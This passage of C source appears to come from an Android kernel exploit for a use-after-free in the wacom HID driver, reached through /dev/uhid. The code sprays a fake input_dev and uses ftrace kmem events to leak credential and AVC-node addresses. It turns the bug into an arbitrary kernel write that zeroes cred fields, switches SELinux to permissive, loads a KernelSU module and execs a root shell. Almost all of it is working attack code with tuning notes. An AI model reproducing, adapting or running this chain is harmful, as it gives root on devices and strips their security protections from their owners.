                }
                if ((site & 0xffff) == CRED_SITE_LOW21)
                    g_tr_sitehit++;
                if (req == CRED_REQ &&
                    (site & 0xffff) == CRED_SITE_LOW21) {
                    last = ptr;
                    pending = ptr;
                    g_cred_site_full = site;
                    int dup = 0;
                    for (int k = 0; k < g_tr_npts; k++)
                        if (g_tr_ptrs[k] == ptr)
                            dup = 1;
                    if (!dup && g_tr_npts < 8)
                        g_tr_ptrs[g_tr_npts++] = ptr;
                } else if (pending &&
                           req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&
                           (site & 0xffff) == BLOB_SITE_LOW21) {
                    if (g_npairs < 8) {
                        g_pair_cred[g_npairs] = pending;
                        g_pair_blob[g_npairs] = ptr;
                        g_npairs++;
                    }
                    pending = 0;
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

/* DZK2: avc_alloc_node+0x38 -> kmem_cache_alloc, link 0xffffffc0086e3d28,
 * low16 = 0x3d28.  A hit gives the freshly allocated avc_node. */
#define AVC_SITE_LOW21 0x3d28UL

static unsigned long long trace_avc_ptr(const unsigned char *b, size_t n,
                                        int pid) {
    unsigned long long last = 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                unsigned long long site;
                unsigned long long ptr;

                if ((int)trace_u32(b, p + 4) != pid) {
                    if (total < 4)
                        break;
                    o += total;
                    continue;
                }
                site = trace_u64(b, p + 8);
                ptr = trace_u64(b, p + 16);
                if ((site & 0xffff) == AVC_SITE_LOW21)
                    last = ptr;
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return last;
}

static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

/* The 4th field of the Uid: line in /proc/self/status is the fsuid. */
static unsigned child_fsuid(void) {
    char sb[2048];
    int f = open("/proc/self/status", O_RDONLY);
    unsigned a = 0, b = 0, c = 0, d = 0;

    if (f < 0)
        return 0xffffffffu;
    {
        int n = (int)read(f, sb, sizeof(sb) - 1);

        close(f);
        if (n <= 0)
            return 0xffffffffu;
        sb[n] = 0;
    }
    {
        char *p = strstr(sb, "\nUid:");

        if (!p)
            return 0xffffffffu;
        if (sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u", &a, &b, &c, &d) < 4)
            return 0xffffffffu;
    }
    return d;
}

static int selinux_enforce_now(void) {
    char b[8];
    int f = open("/sys/fs/selinux/enforce", O_RDONLY);
    int n;

    if (f < 0)
        return -1;
    n = (int)read(f, b, sizeof(b) - 1);
    close(f);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

/*
 * The reclaimed 2k input_dev carries its own vals pointer in the spray
 * payload, so the pad MUTE report's input_handle_event() performs
 *   dev->vals[dev->num_vals++] = {EV_SW, SW_MUTE_DEVICE, 0}
 * with a fully controlled vals pointer: a fixed 8-byte write at an
 * arbitrary kernel address, with no indirect call (so classic CFI never
 * runs).  The pad descriptor maps the touch switch to TOUCHONOFF, so the
 * stored value is 0 and the word is 05 00 0e 00 00 00 00 00.
 *
 * With syn_zero the sw[] state bit is left clear: the switch event is
 * dropped and input_sync()'s EV_SYN/SYN_REPORT appends input_value(0,0,0)
 * instead -- eight clean zero bytes at the same target.
 */
static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    /* kprobe on input_event proves the MUTE report arrives as
     * EV_SW/code=0x0e/**value=0**.  input_handle_event drops the event
     * when !!test_bit(code, dev->sw) == !!value, so the fake dev must
     * start with SW_MUTE_DEVICE asserted for the store to happen. */
    unsigned long long sw_state = 1UL << 14;
    {
        const char *si = getenv("SW_INIT");

        if (si)
            sw_state = strtoull(si, NULL, 0) * (1UL << 14);
    }
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */
    {
        /* MAXV=1 turns every store into an idempotent write at the same
         * address: the flush branch resets num_vals to 0 right after the
         * store, so the 3 MUTE reports no longer walk +0x10/+0x18/+0x20.
         * No handler is attached to the fake dev, so the flush itself is
         * a no-op. */
        const char *mv = getenv("MAXV");

        if (mv)
            max_vals = (unsigned)strtoul(mv, NULL, 0);
    }

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + 0x1d0, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int g_reclaim_diag_done = 0;

/* Crash breadcrumb: append a tag to /data/local/tmp/wb/mark.txt and fsync
 * it before continuing.  A freeze leaves the last tag on disk, which is
 * the only post-mortem signal available when pstore/ramoops is empty. */
static void wb_mark(const char *tag) {
    if (!getenv("WB_MARK"))
        return;
    int fd = open("/data/local/tmp/wb/mark.txt",
                  O_WRONLY | O_CREAT | O_APPEND, 0666);

    if (fd < 0)
        return;
    char b[96];
    int n = snprintf(b, sizeof(b), "%ld %s\n", (long)now_ms(), tag);

    if (n > 0)
        (void)!write(fd, b, (size_t)n);
    fsync(fd);
    close(fd);
}

/* Dump the raw kmem ring around one spray window so we can prove whether
 * the freed input_dev slot was actually reused.  Write-only diagnostic:
 * no kernel state is changed beyond the trace enables, which are undone. */
static void reclaim_diag_dump(void) {
    char path[160];
    unsigned char *tb;

    trace_wr(TR_PATH "/tracing_on", "0");
    mkdir("/data/local/tmp/reclaim_diag", 0777);
    {
        int sfd = open(TR_PATH "/trace", O_RDONLY);
        int dfd = open("/data/local/tmp/reclaim_diag/trace.txt",
                       O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (sfd >= 0 && dfd >= 0) {
            char b[65536];
            ssize_t n;
            long total = 0;
            while (total < (8L << 20) && (n = read(sfd, b, sizeof(b))) > 0) {
                (void)!write(dfd, b, (size_t)n);
                total += n;
            }
        }
        if (sfd >= 0) close(sfd);
        if (dfd >= 0) close(dfd);
    }
    tb = malloc(1UL << 20);
    if (tb) {
        for (int c = 0; c < 8; c++) {
            long n = trace_read_cpu(c, tb, 1UL << 20);
            snprintf(path, sizeof(path),
                     "/data/local/tmp/reclaim_diag/cpu%d.raw", c);
            int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
            if (fd >= 0) {
                if (n > 0)
                    (void)!write(fd, tb, (size_t)n);
                close(fd);
            }
        }
        free(tb);
    }
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kfree\n");
    g_reclaim_diag_done = 1;
    fprintf(stderr, "[diag] raw kmem ring dumped to /data/local/tmp/reclaim_diag\n");
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;
    int diag = getenv("RECLAIM_DIAG") && !g_reclaim_diag_done;

    if (diag) {
        trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kfree\n");
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
    }
    if (!spray_buf)
        return -1;
    /* KEY FIX: pin the whole process to one CPU so the input_dev is freed
     * and reclaimed on the same SLUB per-CPU freelist.  Must happen BEFORE
     * uhid_create (the touch input_dev is allocated on this cpu) and stay
     * through destroy + spray. */
    {
        const char *pc = getenv("PIN_CPU");
        int cpu = pc ? atoi(pc) : 4;
        if (cpu >= 0) {
            cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(cpu, &cs);
            if (sched_setaffinity(0, sizeof(cs), &cs) < 0)
                perror("PIN_CPU sched_setaffinity");
            else if (getenv("UAF_DEBUG"))
                fprintf(stderr, "[uaf] pinned to cpu%d\n", cpu);
        }
    }
    /* The verified 6.18 port creates a fresh socketpair set for every
     * attempt; reusing stale skbs changes the freelist layout. */
    if (getenv("FRESH_SPRAY")) {
        spray_release();
        if (spray_setup() < 0)
            return -1;
    }
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();
        int st_t = pump_until_start(fd_t, t0 + 1500);
        int st_p = pump_until_start(fd_p, t0 + 1500);
        if (getenv("UAF_DEBUG"))
            fprintf(stderr, "[uaf] start touch=%d pad=%d target=%#llx syn=%d\n",
                    st_t, st_p, target, syn_zero);
    }
    wb_mark("started");
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    wb_mark("spray-built");
    if (diag) {
        trace_wr(TR_PATH "/tracing_on", "1");
        trace_wr(TR_PATH "/trace_marker", "UAF_SPRAY_BEGIN");
    }
    /* Destroy in the middle of the spray: tracefs showed the freed slot
     * being taken by evdev_connect/wacom_probe when destroy preceded it. */
    if (getenv("ORIG_ORDER")) {
        /* Exactly the sequence in the publicly verified 6.18 port. */
        uhid_destroy(fd_t);
        if (diag)
            trace_wr(TR_PATH "/trace_marker", "UAF_DESTROY");
        /* 6.1 kvfree_rcu bulk is drained only after KFREE_DRAIN_JIFFIES
         * (5 * HZ).  Until then the freed input_dev is still sitting in
         * the per-CPU bulk array, not on the SLUB freelist, so any spray
         * is guaranteed to miss.  Wait for the drain + grace period. */
        {
            const char *d = getenv("UAF_FREE_DELAY_MS");
            if (d) {
                long ms = atol(d);
                if (ms > 0) {
                    /* Keep draining pad reports while the RCU bulk drain
                     * runs.  Otherwise the HID layer can tear the pad down
                     * for un-answered GET_REPORT/SET_REPORT requests. */
                    long end = now_ms() + ms;
                    while (now_ms() < end)
                        pump_drain(fd_p, now_ms() + 50);
                }
            }
        }
        if (spray_fire(spray_n, spray_buf) < 0)
            goto out;
    } else if (spray_spread_destroy(spray_n, spread_ms, spray_buf, 1, fd_t) < 0) {
        goto out;
    }
    wb_mark("sprayed");
    if (diag)
        trace_wr(TR_PATH "/trace_marker", "UAF_SPRAY_END");
    {
        /* EV_SW is dropped when the reported state equals the current
         * one (input_handle_event: if (old == value) return).  is_touch_on
         * flips on every MUTE_DEVICE=1 report, so send both polarities:
         * whichever value the driver computes first, the second report
         * guarantees a state transition and therefore a vals store. */
        unsigned char r1[2] = { 0x02, 0x02 };
        unsigned char r2[2] = { 0x02, 0x00 };

        wb_mark("rep1");
        uhid_input_raw(fd_p, r1, sizeof(r1));
        wb_mark("rep1-done");
        usleep(2000);
        wb_mark("rep2");
        uhid_input_raw(fd_p, r2, sizeof(r2));
        wb_mark("rep2-done");
        usleep(2000);
        wb_mark("rep3");
        uhid_input_raw(fd_p, r1, sizeof(r1));
        wb_mark("rep3-done");
    }
    wb_mark("reports-done");
    if (diag)
        trace_wr(TR_PATH "/trace_marker", "UAF_REPORT");
    usleep(150000);
    if (diag)
        reclaim_diag_dump();
    rc = 0;
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

/* Eight clean zero bytes at `target`: the switch event is dropped (its
 * state bit is left clear) and input_sync stores EV_SYN{0,0,0} at
 * vals[0].  Used to zero cred->fsuid/fsgid (+0x1c) so root-owned files
 * pass the DAC owner check without CAP_DAC_OVERRIDE. */
static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

/* --- wait-mode child -------------------------------------------------- */

#define CHILD_HELLO 0x9941cce1U

/*
 * The parent leaves /data/local/tmp/ksu.cfg with "inline <slide> <syms>"
 * before releasing the child.  Everything after the credential patch
 * talks through files, so the log is redirected to cve99491.ksu.out.
 * The permissive window was opened by the parent's AVC grant; the loader
 * only has to cover finit_module and then restore Enforcing.
 */
static void ksu_child_stage(void) {
    char cb[256], mode[16] = "", syms[160] = "";
    unsigned long long slide = 0;
    int cf = open("/data/local/tmp/ksu.cfg", O_RDONLY);
    int n, rc;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    unlink("/data/local/tmp/ksu.cfg");
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %159s", mode, &slide, syms) < 2)
        return;
    if (!syms[0])
        snprintf(syms, sizeof syms, "%s",
                 "/data/local/tmp/all_syms_dzj3.txt");
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("KSU mode=%s slide=%#llx\n", mode, slide);
    (void)fsync(1);
    rc = ksu_boot_inline(slide, syms);
    printf("KSU_DONE rc=%d\n", rc);
}

/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, then hand the shell init-owned fds and exec it.
 * Returns only if execl() fails; the caller exits. */
static void child_final_stage(void) {
    {
        int of = open("/data/local/tmp/cve99491.ksu.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("CHILD_FINAL pid=%d uid=%u\n", (int)getpid(),
           (unsigned)getuid());
    ksu_child_stage();
    /* Diagnostic: fork + exec one system binary with init-owned fds;
     * record the wait status in the proof file. */
    int exec_status = -2;
    {
        pid_t p = fork();
        if (p == 0) {
            int of = open("/data/local/tmp/cve99491.exec.out",
                          O_CREAT | O_WRONLY | O_TRUNC, 0644);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            int nf = open("/dev/null", O_RDONLY);
            if (nf >= 0) {
                dup2(nf, 0);
                if (nf > 2)
                    close(nf);
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execl("/system/bin/getenforce", "getenforce", (char *)NULL);
            _exit(111);
        }
        if (p > 0) {
            int ws = 0;
            waitpid(p, &ws, 0);
            exec_status = ws;
        }
    }
    /* In-process proof: this task now runs with the patched credential. */
    {
        int pf = open("/data/local/tmp/cve99491.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (pf >= 0) {
            char ctx[128] = "?";
            int cf = open("/proc/self/attr/current", O_RDONLY);
            if (cf >= 0) {
                int n = (int)read(cf, ctx, sizeof(ctx) - 1);
                close(cf);
                if (n > 0) {
                    while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                        n--;
                    ctx[n] = 0;
                }
            }
            char caps[512] = "";
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    static const char *keys[] = {
                        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:"
                    };
                    size_t cl = 0;
                    for (int k = 0; k < 4; k++) {
                        char *p = strstr(sb, keys[k]);
                        if (!p)
                            continue;
                        char *e = strchr(p, '\n');
                        int len = e ? (int)(e - p) : (int)strlen(p);
                        if (cl + (size_t)len + 2 < sizeof(caps)) {
                            memcpy(caps + cl, p, (size_t)len);
                            cl += (size_t)len;
                            caps[cl++] = '\n';
                            caps[cl] = 0;
                        }
                    }
                }
            }
            char out[768];
            int on = snprintf(out, sizeof out,
                              "CHILD uid=%u euid=%u gid=%u pid=%d\n"
                              "ctx=%s\n%s"
                              "exec_status=%#x (0=ran, status<<8 =failed, "
                              "low7=signal)\n",
                              (unsigned)getuid(), (unsigned)geteuid(),
                              (unsigned)getgid(), (int)getpid(), ctx, caps,
                              (unsigned)exec_status);
            (void)!write(pf, out, (size_t)on);
            close(pf);
        }
    }
    /* Hand the shell fds opened by this (ksu) domain: inherited
     * shell-labelled fds would be denied by the fd-use check after the
     * domain move. */
    {
        int of = open("/data/local/tmp/cve99491.sh.out",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (of >= 0) {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
        int nf = open("/dev/null", O_RDONLY);
        if (nf >= 0) {
            dup2(nf, 0);
            if (nf > 2)
                close(nf);
        }
        for (int i = 3; i < 64; i++)
            close(i);
    }
    execl("/system/bin/sh", "sh", "-c",
          "id; echo ---; getenforce; echo ---; "
          "cat /proc/self/attr/current; echo ---; "
          "grep -E '^(Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):' "
          "/proc/self/status",
          (char *)NULL);
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        ssize_t n;
        struct pollfd pf;

        /* A plain read() blocks here, so the idle branch below would never
         * run.  Poll with a timeout instead: that keeps the command path
         * intact and gives the cap_capable spy a chance to fire. */
        pf.fd = 3;
        pf.events = POLLIN;
        pf.revents = 0;
        if (poll(&pf, 1, 50) <= 0) {
            if (getenv("CHILD_CAPSPY"))
                (void)sethostname("wbprobe", 7);
            continue;
        }
        n = read(3, &c, 1);
        uint32_t ids[2];
        if (n <= 0) {
            usleep(10000);
            continue;
        }
        ids[0] = (uint32_t)getuid();
        ids[1] = (uint32_t)getgid();
        if (c == 'X') {
            /* Wait for the flag file the parent creates after the cred
             * patch.  init may open shell_data_file, so the polling keeps
             * working across the SID move. */
            for (int i = 0; i < 1200; i++) {
                int gf = open("/data/local/tmp/go.flag", O_RDONLY);
                if (gf >= 0) {
                    char gb;
                    (void)!read(gf, &gb, 1);
                    close(gf);
                    break;
                }
                usleep(100000);
            }
            child_final_stage();
            _exit(3);
        } else if (c == 'S') {
            /* Calibration stop: parent proved the primitive and wants a
             * clean shutdown without the KSU final stage. */
            _exit(0);
        } else if (c == 'E') {
            /* Userspace side channel for the direct vals path: the
             * caller writes cred+0x10, so euid reports the hit. */
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'F') {
            /* fsuid oracle: KDP protects euid/uid/caps but generally not
             * fsuid.  The caller writes cred+0x18 (fsuid@+0x1c high word
             * becomes 0).  Report FsUid from /proc/self/status. */
            uint32_t fsu = 0xffffffffu;
            int uid_quad = 0;
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    /* Android procfs has no FsUid: line; Uid: carries
                     * real effective saved fsuid.  Parse the 4th field. */
                    char *p = strstr(sb, "Uid:");
                    if (p) {
                        unsigned a,b,c,d;
                        if (sscanf(p + 4, "%u %u %u %u", &a,&b,&c,&d) == 4) {
                            /* Pack the low byte of each uid: real|euid<<8|
                             * saved<<16|fsuid<<24.  One shot shows which
                             * cred word the store actually landed on. */
                            fsu = ((a & 0xff)) | ((b & 0xff) << 8) |
                                  ((c & 0xff) << 16) | ((d & 0xff) << 24);
                            uid_quad = 1;
                        }
                    }
                }
            }
            (void)!write(4, &fsu, sizeof(fsu));
        } else if (c == 'C') {
            uint64_t caps[2] = { 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                }
            }
            (void)!write(4, caps, sizeof(caps));
        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the new avc_node address.  The enforce file is
             * opened through its owner DAC bits (fsuid 0); the write is
             * denied until the parent patches the node's flags. */
            unsigned long long node = 0;
            unsigned char *tb = malloc(TRACE_BUF_BYTES);
            int cpu = sched_getcpu();
            int open_ok = 0, oerr = 0;
            unsigned fsu = child_fsuid();

            if (cpu < 0)
                cpu = 0;
            trace_reset();
            trace_wr(TR_PATH "/tracing_on", "1");
            {
                int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (ef >= 0) {
                    open_ok = 1;
                    (void)!write(ef, "0", 1);
                    close(ef);
                } else {
                    oerr = errno;
                }
            }
            trace_wr(TR_PATH "/tracing_on", "0");
            if (tb) {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                /* Without a successful open the write never reaches
                 * sel_write_enforce, so any avc allocation in the
                 * window belongs to another check and must not be
                 * patched. */
                if (open_ok && tn > 0)
                    node = trace_avc_ptr(tb, (size_t)tn, (int)getpid());
                free(tb);
            }
            printf("[child] avc trigger open=%d errno=%d fsuid=%u "
                   "node=%#llx\n", open_ok, oerr, fsu, node);
            {
                struct {
                    uint64_t node;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                } rb;

                rb.node = node;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                (void)!write(4, &rb, sizeof(rb));
            }
        } else if (c == 'R') {
            uint32_t enf = 0xffffffffu;
            int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
            }
            enf = (uint32_t)selinux_enforce_now();
            printf("[child] avc retry enforce=%u\n", enf);
            (void)!write(4, &enf, sizeof(enf));
        } else if (c == 'Q') {
            _exit(0);
        }
    }
}

static int read_full(int fd, void *buf, size_t n) {
    unsigned char *p = buf;
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */
static pid_t spawn_wait_child(int cpu, int *go_out, int *st_out) {
    int go[2], st[2];
    if (pipe(go) || pipe(st))
        return -1;
    pid_t p = fork();
    if (p == 0) {
        char ch;
        int g2, s2;
        cpu_set_t set;
        close(go[1]);
        close(st[0]);
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        sched_setaffinity(0, sizeof(set), &set);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        /* The euid oracle is only meaningful if the child does NOT already
         * hold the uid we are trying to obtain.  When the parent runs as
         * root (e.g. under `su -c`), geteuid() would report 0 regardless of
         * whether the store landed, producing a false positive.  CHILD_UID
         * drops the child to a fixed unprivileged uid so the oracle tests
         * the kernel primitive instead of the caller's privilege. */
        {
            const char *cu = getenv("CHILD_UID");

            if (cu) {
                uid_t u = (uid_t)strtoul(cu, NULL, 0);

                (void)setresgid(u, u, u);
                (void)setgroups(0, NULL);
                (void)setresuid(u, u, u);
            }
        }
        if (read(3, &ch, 1) != 1)
            _exit(126);
        execl("/proc/self/exe", "exp", "wait", (char *)NULL);
        _exit(127);
    }
    if (p < 0) {
        close(go[0]);
        close(go[1]);
        close(st[0]);
        close(st[1]);
        return -1;
    }
    close(go[0]);
    close(st[1]);
    *go_out = go[1];
    *st_out = st[0];
    return p;
}

/* Read-only probe: does the pad MUTE report actually produce an EV_SW
 * event on the touch evdev node?  No destroy, no patch, no kernel writes
 * other than /dev/uhid. */
static void mute_probe_mode(void) {
    int fd_t = uhid_open(), fd_p = uhid_open(), ev_t = -1, ev_p = -1;
    static const unsigned char seq[][2] = {
        { 0x02, 0x00 }, { 0x02, 0x02 }, { 0x02, 0x00 }, { 0x02, 0x01 }
    };
    unsigned char tmp[4096];
    struct input_event evs[64];
    DIR *d, *ed;
    struct dirent *de, *ee;

    if (fd_t < 0 || fd_p < 0) {
        printf("[-] uhid open failed\n");
        return;
    }
    uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101,
                rdesc_touch, sizeof(rdesc_touch));
    uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102,
                rdesc_pad, sizeof(rdesc_pad));
    usleep(700000);

    d = opendir("/sys/class/input");
    if (d) {
        while ((de = readdir(d))) {
            char np[192], dp[224], ep[288], vp[320], name[128] = "";
            FILE *f;
            if (strncmp(de->d_name, "input", 5))
                continue;
            snprintf(np, sizeof(np), "/sys/class/input/%s/name", de->d_name);
            f = fopen(np, "r");
            if (!f)
                continue;
            if (fgets(name, sizeof(name), f))
                name[strcspn(name, "\r\n")] = 0;
            fclose(f);
            printf("[probe] %s name=%s\n", de->d_name, name);

            snprintf(dp, sizeof(dp), "/sys/class/input/%s", de->d_name);
            ed = opendir(dp);
            if (!ed)
                continue;
            while ((ee = readdir(ed))) {
                if (strncmp(ee->d_name, "event", 5))
                    continue;
                snprintf(ep, sizeof(ep), "%s/%s/uevent", dp, ee->d_name);
                f = fopen(ep, "r");
                if (!f)
                    continue;
                char line[256];
                while (fgets(line, sizeof(line), f)) {
                    if (strncmp(line, "DEVNAME=", 8))
                        continue;
                    line[strcspn(line, "\r\n")] = 0;
                    snprintf(vp, sizeof(vp), "/dev/%s", line + 8);
                    int fd = open(vp, O_RDONLY | O_NONBLOCK);
                    printf("    %s -> %s fd=%d\n", ee->d_name, vp, fd);
                    if (strstr(name, NAME_TOUCH) && ev_t < 0)
                        ev_t = fd;
                    else if (strstr(name, NAME_PAD) && ev_p < 0)
                        ev_p = fd;
                    else
                        close(fd);
                }
                fclose(f);
            }
            closedir(ed);
        }
        closedir(d);
    }
    while (ev_t >= 0 && read(ev_t, tmp, sizeof(tmp)) > 0)
        ;
    while (ev_p >= 0 && read(ev_p, tmp, sizeof(tmp)) > 0)
        ;

    /* Decisive precondition test: destroy the touch sibling, then send the
     * pad MUTE report.  If shared->touch_input is still dangling (vulnerable
     * kernel), the EV_SW still lands on the freed touch input_dev and no
     * fault occurs.  If the vendor backported the fix (touch_input NULLed),
     * the pad path skips it and the touch evdev sees nothing. */
    if (getenv("MUTE_AFTER_DESTROY")) {
        printf("[probe] DESTROY touch, keep fd open\n");
        uhid_destroy(fd_t);
        usleep(300000);
        /* touch evdev node is gone; report goes to pad only. */
    }

    for (unsigned s = 0; s < sizeof(seq) / sizeof(seq[0]); s++) {
        printf("[*] report %02x %02x -> ", seq[s][0], seq[s][1]);
        int rc = uhid_input_raw(fd_p, seq[s], sizeof(seq[s]));
        printf("write=%d\n", rc);
        usleep(250000);
        int fds[2] = { ev_t, ev_p };
        const char *tags[2] = { "touch", "pad" };
        for (int q = 0; q < 2; q++) {
            if (fds[q] < 0)
                continue;
            ssize_t n = read(fds[q], evs, sizeof(evs));
            int cnt = n > 0 ? (int)(n / sizeof(struct input_event)) : 0;
            printf("    %s read=%zd events=%d\n", tags[q], n, cnt);
            for (int k = 0; k < cnt; k++)
                printf("      type=%u code=%u value=%d\n",
                       evs[k].type, evs[k].code, evs[k].value);
        }
    }
    if (ev_t >= 0)
        close(ev_t);
    if (ev_p >= 0)
        close(ev_p);

    d = opendir("/sys/bus/hid/drivers/wacom");
    printf("[*] wacom binds:");
    if (d) {
        while ((de = readdir(d)))
            if (strstr(de->d_name, "0003"))
                printf(" %s", de->d_name);
        closedir(d);
    }
    printf("\n");
    uhid_destroy(fd_p);
    close(fd_p);
    uhid_destroy(fd_t);
    close(fd_t);
}

static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s [--spray N] [--spread N MS] [--cpu N] [--syms PATH]\n"
        "  Runs the full EXP chain: wacom OOB KASLR leak, kmem-trace cred\n"
